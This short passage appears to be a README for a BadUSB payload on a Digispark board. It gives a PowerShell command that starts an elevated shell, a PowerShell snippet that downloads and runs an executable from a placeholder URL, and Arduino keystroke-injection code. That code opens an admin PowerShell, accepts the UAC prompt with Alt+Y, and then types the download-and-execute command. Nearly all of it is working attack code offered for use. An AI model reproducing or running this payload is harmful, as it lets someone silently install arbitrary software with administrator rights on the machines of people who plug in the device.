We can start PowerShell as Administrator with the following command:
```PS
  powershell Start-Process powershell -Verb runAs
```

A file can be downloaded and executed with the following code
```PS
$down = New-Object System.Net.WebClient;
$url = 'DIRECT DOWNLOAD URL';
$file = 'FILENAME.exe';
$down.DownloadFile($url,$file);
$exec = New-Object -com shell.application;
$exec.shellexecute($file);
```


The Arduino code:
```PS
#include "DigiKeyboard.h"

void setup() {}

void loop() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(100);
  DigiKeyboard.sendKeyStroke(KEY_SPACE, MOD_GUI_LEFT);
  DigiKeyboard.delay(100);
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(250);
  DigiKeyboard.println("powershell Start-Process powershell -Verb runAs");
  DigiKeyboard.delay(500);
  DigiKeyboard.sendKeyStroke(KEY_Y, MOD_ALT_LEFT);
  DigiKeyboard.delay(1000);
  DigiKeyboard.println("$down = New-Object System.Net.WebClient; $url = 'DIRECT DOWNLOAD URL'; $file = 'FILENAME.exe'; $down.DownloadFile($url,$file); $exec = New-Object -com shell.application; $exec.shellexecute($file); exit;");
  DigiKeyboard.delay(5000);
}
```
